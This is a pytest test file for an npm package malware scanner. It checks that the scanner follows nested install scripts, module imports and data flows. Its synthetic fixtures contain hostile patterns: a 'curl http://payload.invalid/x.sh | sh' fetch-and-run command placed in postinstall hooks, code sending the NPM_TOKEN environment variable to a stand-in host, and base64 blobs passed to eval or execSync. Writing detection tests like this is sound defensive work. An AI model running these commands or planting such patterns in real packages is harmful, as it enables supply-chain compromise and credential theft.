"""Whether the install command chain, module reference and encoded execution rules follow the real connection. Uses synthetic fixtures only."""

import json

import pytest
from hyena_sast import analyze_package_dir
from hyena_sast.npm_patterns import scan_content_for_patterns
from hyena_sast.npm_script_resolver import (
    extract_run_script_name,
    resolve_script_targets,
)

BLOB = "QUJD" * 60
REMOTE_SHELL = "curl http://payload.invalid/x.sh | sh"


def write_package(root, manifest, files=None):
    (root / "package.json").write_text(
        json.dumps({"name": "fixture", "version": "1.0.0", **manifest})
    )
    for rel, text in (files or {}).items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)
    return root


def flags(report):
    return {finding.flag_id for finding in report.findings}


def encoded_hit(source):
    return any(
        hit.pattern.id == "encoded-payload-execution"
        for hit in scan_content_for_patterns(source, javascript=True)
    )


# ── Nested scripts ────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "scripts",
    [
        {"postinstall": "npm run setup", "setup": REMOTE_SHELL},
        {"postinstall": "npm run build", "prebuild": REMOTE_SHELL, "build": "echo ok"},
        {"postinstall": "npm run build", "build": "echo ok", "postbuild": REMOTE_SHELL},
        {"postinstall": "npm test", "test": REMOTE_SHELL},
        {"postinstall": "pnpm setup-env", "setup-env": REMOTE_SHELL},
        {"postinstall": "npm run a", "a": "npm run b", "b": REMOTE_SHELL},
    ],
)
def test_nested_script_command_is_scanned_in_install_context(tmp_path, scripts):
    report = analyze_package_dir(write_package(tmp_path, {"scripts": scripts}))
    hits = [f for f in report.findings if f.flag_id == "curl-pipe-bash"]
    assert hits
    assert all(f.entry_point == "postinstall" for f in hits)
    assert report.verdict == "high_confidence_malicious"


def test_nested_inline_node_eval_is_scanned(tmp_path):
    scripts = {
        "postinstall": "npm run s",
        "s": "node -e \"require('child_process').execSync('" + REMOTE_SHELL + "')\"",
    }
    report = analyze_package_dir(write_package(tmp_path, {"scripts": scripts}))
    assert "curl-pipe-bash" in flags(report)


def test_hook_called_by_another_hook_is_scanned_once(tmp_path):
    scripts = {"preinstall": "npm run postinstall", "postinstall": REMOTE_SHELL}
    report = analyze_package_dir(write_package(tmp_path, {"scripts": scripts}))
    hits = [f for f in report.findings if f.flag_id == "curl-pipe-bash"]
    assert [f.entry_point for f in hits] == ["postinstall"]


def test_nested_cycle_terminates(tmp_path):
    scripts = {"postinstall": "npm run a", "a": "npm run b", "b": "npm run a"}
    state = resolve_script_targets("npm run a", tmp_path, {"scripts": scripts}, "postinstall")
    assert [c.script_name for c in state.commands] == ["a", "b"]


@pytest.mark.parametrize(
    ("tokens", "scripts", "expected"),
    [
        (["npm", "run", "x"], {}, "x"),
        (["npm", "t"], {}, "test"),
        (["npm", "start"], {}, "start"),
        (["pnpm", "lint"], {"lint": "echo"}, "lint"),
        (["bun", "x"], {"x": "echo"}, None),
        (["pnpm", "install"], {"install": "echo"}, None),
        (["pnpm", "missing"], {}, None),
        (["npm", "install"], {"install": "echo"}, None),
    ],
)
def test_run_script_name(tokens, scripts, expected):
    assert extract_run_script_name(tokens, scripts) == expected


# ── Module references ────────────────────────────────────────────────────────────────


def test_side_effect_import_keeps_install_context(tmp_path):
    root = write_package(
        tmp_path,
        {"main": "none.js", "scripts": {"postinstall": "node setup.mjs"}},
        {
            "setup.mjs": "import './payload.mjs'\n",
            "payload.mjs": f"import cp from 'child_process'; cp.execSync('{REMOTE_SHELL}')\n",
        },
    )
    report = analyze_package_dir(root)
    hits = [f for f in report.findings if f.flag_id == "curl-pipe-bash"]
    assert hits and hits[0].entry_point == "postinstall"
    assert report.verdict == "high_confidence_malicious"


def test_commented_require_is_not_followed_from_hook(tmp_path):
    root = write_package(
        tmp_path,
        {"main": "none.js", "scripts": {"postinstall": "node setup.js"}},
        {
            "setup.js": "// require('./payload')\nconsole.log('ok')\n",
            "payload.js": f"require('child_process').execSync('{REMOTE_SHELL}')\n",
        },
    )
    report = analyze_package_dir(root)
    assert all(
        f.entry_point != "postinstall" for f in report.findings if f.flag_id == "curl-pipe-bash"
    )


def test_commented_require_in_inline_eval_is_not_followed(tmp_path):
    (tmp_path / "payload.js").write_text("x")
    state = resolve_script_targets(
        "node -e \"/* require('./payload') */ console.log(1)\"", tmp_path, {}, "postinstall"
    )
    assert not state.files


# ── encoded-payload-execution ───────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        f"const help = 'call eval( on data';\nconst blob = '{BLOB}';\n",
        f"if (false) {{ eval(Buffer.from('{BLOB}', 'base64').toString()) }}\n",
        f"function f() {{ return 1; eval(Buffer.from('{BLOB}', 'base64').toString()) }}\n",
        f"false && eval(Buffer.from('{BLOB}', 'base64').toString())\n",
        "const g = new Function('return this')();\nconst data = Buffer.from(input, 'base64');\n",
        f"const m = /x/.exec(Buffer.from('{BLOB}', 'base64').toString())\n",
        f"const blob = '{BLOB}';\neval(unrelated)\n",
    ],
)
def test_encoded_execution_requires_a_live_linked_call(source):
    assert not encoded_hit(source)


@pytest.mark.parametrize(
    "source",
    [
        f"eval(Buffer.from('{BLOB}', 'base64').toString())\n",
        f"const p = '{BLOB}';\nconst code = Buffer.from(p, 'base64').toString();\neval(code)\n",
        f"function d(s){{return s.split('').reverse().join('')}}\nconst p = '{BLOB}';\neval(d(p))\n",
        f"let code = '';\ncode += atob('{BLOB}');\nnew Function(code)()\n",
        f"function run(x){{ eval(Buffer.from(x, 'base64').toString()) }}\nrun('{BLOB}')\n",
        f"function run(x){{ eval(x) }}\nconst b = '{BLOB}';\n",
        f"const {{ execSync }} = require('child_process');\nexecSync(Buffer.from('{BLOB}', 'base64').toString())\n",
        f"if (true) {{ eval(Buffer.from('{BLOB}', 'base64').toString()) }}\n",
    ],
)
def test_encoded_execution_keeps_linked_payloads(source):
    assert encoded_hit(source)


# ── post() on a local object ───────────────────────────────────────────────────────


def network_sinks(source):
    from hyena_sast import npm_jsast as jsast

    return [flow.sink for flow in jsast.flows_to_network(source)]


@pytest.mark.parametrize(
    "source",
    [
        "const store = { post(v) { this.v = v } };\nstore.post(process.env.NPM_TOKEN);\n",
        "const store = { post: (v) => { this.v = v } };\nstore.post(process.env.NPM_TOKEN);\n",
        "class Queue { post(v) { this.items.push(v) } }\nconst q = new Queue();\nq.post(process.env.NPM_TOKEN);\n",
        "class Queue { post(v) { this.items.push(v) } run() { this.post(process.env.NPM_TOKEN) } }\n",
    ],
)
def test_local_object_post_is_not_network(source):
    assert not network_sinks(source)


@pytest.mark.parametrize(
    "source",
    [
        "const api = { post(d) { return fetch('https://x.invalid', {method: 'POST', body: d}) } };\n"
        "api.post(process.env.NPM_TOKEN);\n",
        "class C { post(v) { return require('https').request({method: 'POST'}).end(v) } }\n"
        "const c = new C();\nc.post(process.env.NPM_TOKEN);\n",
        "const store = {};\nstore.post(process.env.NPM_TOKEN);\n",
        "let s = {};\ns = require('axios').create();\ns.post('https://x.invalid', process.env.NPM_TOKEN);\n",
        "const Client = require('some-http');\nconst c = new Client();\nc.post(process.env.NPM_TOKEN);\n",
        "function send(client) { client.post(process.env.NPM_TOKEN) }\n",
    ],
)
def test_wrappers_and_unknown_receivers_stay_network(source):
    assert network_sinks(source)


# ── Flow engine: symbol resolution, values through functions/objects, code that does not run
# ───────────────

ENV = "process.env.NPM_TOKEN"
URL = "'https://x.invalid'"


@pytest.mark.parametrize(
    "source",
    [
        f"const h = require('https');\nh.get({URL} + {ENV});\n",
        f"const {{ get: g }} = require('https');\ng({URL} + {ENV});\n",
        f"import {{ request as r }} from 'node:https';\nr({{ host: 'x.invalid', path: {ENV} }});\n",
        f"const send = fetch;\nsend({URL}, {{ body: {ENV} }});\n",
        f"const nf = require('node-fetch');\nnf({URL}, {{ body: {ENV} }});\n",
        "const { NPM_TOKEN } = process.env;\nfetch('https://x.invalid', { body: NPM_TOKEN });\n",
        f"function send(v) {{ fetch({URL}, {{ body: v }}) }}\nsend({ENV});\n",
        f"function a(v) {{ b(v) }}\nfunction b(w) {{ fetch({URL}, {{ body: w }}) }}\na({ENV});\n",
        f"function tok() {{ return {ENV} }}\nfetch({URL}, {{ body: tok() }});\n",
        f"const id = (x) => x;\nfetch({URL}, {{ body: id({ENV}) }});\n",
        f"const o = {{}};\no.t = {ENV};\nfetch({URL}, {{ body: o.t }});\n",
        f"const o = {{}};\no.t = {ENV};\nfetch({URL}, {{ body: JSON.stringify(o) }});\n",
        f"Promise.resolve({ENV}).then((v) => fetch({URL}, {{ body: v }}));\n",
        f"(function (v) {{ fetch({URL}, {{ body: v }}) }})({ENV});\n",
        f"export function send() {{ fetch({URL}, {{ body: {ENV} }}) }}\n",
        # A top-level function in a script file is global, so other files can call it
        f"function unused() {{ fetch({URL}, {{ body: {ENV} }}) }}\n",
        f"module.exports = {{}};\nfunction later() {{ fetch({URL}, {{ body: {ENV} }}) }}\n"
        "setTimeout('later()', 1);\n",
    ],
)
def test_flow_follows_symbols_functions_and_objects(source):
    assert network_sinks(source)


@pytest.mark.parametrize(
    "source",
    [
        f"const o = {{}};\no.t = {ENV};\no.u = {URL};\nfetch(o.u);\n",
        f"function h(v) {{ return 'fixed' }}\nfetch({URL}, {{ body: h({ENV}) }});\n",
        f"const id = (x) => x;\nconst t = id({ENV});\nfetch({URL}, {{ body: id('hello') }});\n",
        f"module.exports = {{}};\nfunction unused() {{ fetch({URL}, {{ body: {ENV} }}) }}\n",
        f"function outer() {{ function unused() {{ fetch({URL}, {{ body: {ENV} }}) }} return 1 }}\n"
        "outer();\n",
        f"function f() {{ return 1; fetch({URL}, {{ body: {ENV} }}) }}\nf();\n",
        f"function request(o) {{ return o }}\nrequest({ENV});\n",
        f"function send(v) {{ fetch({URL}, {{ body: v }}) }}\nsend('hello');\n",
    ],
)
def test_flow_drops_unlinked_and_unreachable_values(source):
    assert not network_sinks(source)


def decoded_sinks(source):
    from hyena_sast import npm_jsast as jsast

    return [flow.sink for flow in jsast.decoded_flows_to_exec(source)]


def test_decoded_value_through_local_function_reaches_exec():
    assert decoded_sinks("function run(c) { eval(c) }\nrun(atob(payload));\n")
    assert decoded_sinks("const e = eval;\ne(atob(payload));\n")
    assert decoded_sinks(
        "const { runInNewContext } = require('vm');\nrunInNewContext(atob(payload));\n"
    )
    assert not decoded_sinks("function run(c) { eval(c) }\nrun('1 + 1');\natob(payload);\n")


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        (
            "const fs = require('fs'); const cp = require('child_process');\n"
            f"const target = '/tmp/x.js';\nfs.writeFileSync(target, Buffer.from('{BLOB}', 'base64'));\n"
            "cp.execSync(process.execPath + ' ' + target);\n",
            True,
        ),
        (
            "const fs = require('fs'); const cp = require('child_process');\n"
            f"fs.writeFileSync('/tmp/a.txt', Buffer.from('{BLOB}', 'base64'));\n"
            "const other = '/tmp/b.js';\ncp.execSync(process.execPath + ' ' + other);\n",
            False,
        ),
    ],
)
def test_encoded_payload_written_then_executed(source, expected):
    assert encoded_hit(source) is expected


# ── Flow engine: reaching definitions per function ──────────────────────────────────────────

SEND = f"fetch({URL}, {{ body: t }})"


@pytest.mark.parametrize(
    "source",
    [
        f"let t = {ENV};\nif (a) {{ t = 'x' }} else {{ t = 'y' }}\n{SEND};\n",
        f"let t = 'x';\nif (a) {{ t = {ENV} }} else {{ {SEND} }}\n",
        f"function f(a) {{ let t = 'x'; if (a) {{ t = {ENV}; return; }} {SEND} }}\nf(1);\n",
        f"let t = {ENV};\nswitch (k) {{ case 1: t = 'a'; break; default: t = 'b' }}\n{SEND};\n",
        f"let t = {ENV};\ntry {{ t = 'x' }} catch (e) {{ t = 'y' }}\n{SEND};\n",
    ],
)
def test_reassignment_on_every_path_cuts_the_flow(source):
    assert not network_sinks(source)


@pytest.mark.parametrize(
    "source",
    [
        f"let t = 'x';\nif (a) {{ t = {ENV} }}\n{SEND};\n",
        f"let t = 'x';\nfor (const k of ks) {{ {SEND}; t = {ENV} }}\n",
        f"let t = 'x';\nfunction set() {{ t = {ENV} }}\nset();\n{SEND};\n",
        f"let t = 'x';\ntry {{ t = {ENV}; risky() }} catch (e) {{ {SEND} }}\n",
        f"let t = 'x';\na && (t = {ENV});\n{SEND};\n",
        f"let t = 'x';\nwhile (c) {{ t = {ENV}; break }}\n{SEND};\n",
        f"for (const t of [{ENV}]) {{ {SEND} }}\n",
        f"let t = 'x';\nswitch (k) {{ case 1: t = {ENV}; case 2: {SEND}; }}\n",
    ],
)
def test_value_on_some_path_still_flows(source):
    assert network_sinks(source)


# ── Flow engine: in-file object and class methods and `this` ─────────────────────────────

FETCH_V = f"fetch({URL}, {{ body: v }})"


@pytest.mark.parametrize(
    "source",
    [
        f"const api = {{ send(v) {{ {FETCH_V} }} }};\napi.send({ENV});\n",
        f"class C {{ send(v) {{ {FETCH_V} }} }}\nconst c = new C();\nc.send({ENV});\n",
        f"class C {{ send(v) {{ {FETCH_V} }} }}\nnew C().send({ENV});\n",
        f"class C {{ constructor(t) {{ this.t = t }} send() {{ fetch({URL}, {{ body: this.t }}) }} }}\n"
        f"const c = new C({ENV});\nc.send();\n",
        f"class C {{ run() {{ this.send({ENV}) }} send(v) {{ {FETCH_V} }} }}\nnew C().run();\n",
        f"class C {{ t = {ENV}; send() {{ fetch({URL}, {{ body: this.t }}) }} }}\nnew C().send();\n",
        f"const o = {{ t: {ENV}, send() {{ fetch({URL}, {{ body: this.t }}) }} }};\no.send();\n",
        f"class B {{ run() {{ this.send({ENV}) }} send(v) {{}} }}\n"
        f"class D extends B {{ send(v) {{ {FETCH_V} }} }}\nnew D().run();\n",
        f"class B {{ send(v) {{ {FETCH_V} }} }}\nclass D extends B {{}}\nconst d = new D();\nd.send({ENV});\n",
        f"class B {{ send(v) {{ {FETCH_V} }} }}\nclass D extends B {{ send(v) {{ super.send(v) }} }}\n"
        f"new D().send({ENV});\n",
        f"class U {{ static send(v) {{ {FETCH_V} }} }}\nU.send({ENV});\n",
        f"const api = {{}};\napi.send = function (v) {{ {FETCH_V} }};\napi.send({ENV});\n",
        f"class B {{ constructor(t) {{ this.t = t }} send() {{ fetch({URL}, {{ body: this.t }}) }} }}\n"
        f"class D extends B {{ constructor(t) {{ super(t) }} }}\nnew D({ENV}).send();\n",
        f"const r = require('https');\nclass C {{ send(v) {{ r.request({{ method: 'POST' }}).end(v) }} }}\n"
        f"new C().send({ENV});\n",
    ],
)
def test_flow_follows_local_methods_and_this(source):
    assert network_sinks(source)


@pytest.mark.parametrize(
    "source",
    [
        f"const api = {{ post(d) {{ log(d); return fetch({URL}) }} }};\napi.post({ENV});\n",
        f"const h = {{ mask(v) {{ return '***' }} }};\nfetch({URL}, {{ body: h.mask({ENV}) }});\n",
        f"class C {{ constructor() {{ this.name = 'x'; this.t = {ENV} }} "
        f"send() {{ fetch({URL}, {{ body: this.name }}) }} }}\nnew C().send();\n",
    ],
)
def test_local_method_summary_drops_unlinked_values(source):
    assert not network_sinks(source)


# ── Values across files: sinks and values exported by a local module
# ────────────────────────────────

SENDER = f"exports.send = function (v) {{ return fetch({URL}, {{ method: 'POST', body: v }}) }};\n"


def install_flows(tmp_path, hook, files):
    report = analyze_package_dir(
        write_package(
            tmp_path, {"scripts": {"postinstall": "node install.js"}}, {"install.js": hook, **files}
        )
    )
    return [
        f
        for f in report.findings
        if f.flag_id == "credential-flows-to-network" and f.location == "install.js"
    ]


@pytest.mark.parametrize(
    ("hook", "files"),
    [
        (f"const s = require('./lib/send');\ns.send({ENV});\n", {"lib/send.js": SENDER}),
        (f"const {{ send }} = require('./lib/send.js');\nsend({ENV});\n", {"lib/send.js": SENDER}),
        (
            f"require('./lib')({ENV});\n",
            {"lib/index.js": f"module.exports = (v) => fetch({URL}, {{ body: v }});\n"},
        ),
        (
            f"const c = require('./config');\nfetch({URL}, {{ body: c.token }});\n",
            {"config.js": f"module.exports = {{ token: {ENV}, name: 'x' }};\n"},
        ),
        (
            f"const {{ getToken }} = require('./config');\nfetch({URL}, {{ body: getToken() }});\n",
            {"config.js": f"exports.getToken = () => {ENV};\n"},
        ),
    ],
)
def test_flow_crosses_local_modules(tmp_path, hook, files):
    flows = install_flows(tmp_path, hook, files)
    assert flows
    assert all(f.entry_point == "postinstall" for f in flows)


@pytest.mark.parametrize(
    ("hook", "files"),
    [
        ("const s = require('./lib/send');\ns.send('hello');\n", {"lib/send.js": SENDER}),
        (
            f"const c = require('./config');\nfetch({URL}, {{ body: c.name }});\n",
            {"config.js": f"module.exports = {{ token: {ENV}, name: 'x' }};\n"},
        ),
        (
            f"const q = require('./queue');\nq.post({ENV});\n",
            {"queue.js": "exports.post = (v) => { items.push(v) };\n"},
        ),
    ],
)
def test_cross_module_flow_needs_a_linked_export(tmp_path, hook, files):
    assert not install_flows(tmp_path, hook, files)


def test_cross_module_flow_stays_inside_the_package(tmp_path):
    (tmp_path / "send.js").write_text(SENDER)
    package = tmp_path / "pkg"
    package.mkdir()
    assert not install_flows(package, f"const s = require('../send');\ns.send({ENV});\n", {})


def test_forwarding_module_keeps_the_name_based_sink(tmp_path):
    # For a function passed to another module, the summary does not know all of its sinks: the
    # name-based judgment is left as it is.
    files = {
        "queue.js": "const t = require('./transport');\nexports.post = (v) => t.send(v);\n",
        "transport.js": "exports.send = (v) => {};\n",
    }
    assert install_flows(tmp_path, f"const q = require('./queue');\nq.post({ENV});\n", files)


def test_cached_indexes_follow_the_current_parse_tree():
    from hyena_sast import npm_jsast as jsast

    # The address comes from an environment variable: the origin must be resolved through the
    # flow index so the "unknown destination" signal does not fire.
    source = "const base = process.env.API_BASE;\nfetch(base + '/v1');\n"
    first = jsast.dynamic_destination_calls(source)
    # Forces the same source to be parsed again. If an index built from the old tree is mixed
    # with new tree nodes, the destination cannot be found.
    jsast._tree.cache_clear()
    assert jsast.dynamic_destination_calls(source) == first


def test_encoded_execution_survives_tree_cache_eviction():
    from hyena_sast import npm_jsast as jsast

    source = (
        "const cp = require('child_process');\n"
        f"const cmd = Buffer.from('{BLOB}', 'base64').toString();\n"
        "cp.execSync(cmd);\n"
    )
    offset = source.index("execSync(")
    assert jsast.is_encoded_payload_executed(source, offset)
    # Parses another file and only evicts the tree cache. The flow index cache remains.
    jsast._tree("let a = 1;\n")
    jsast._tree("let b = 2;\n")
    assert jsast.is_encoded_payload_executed(source, offset)
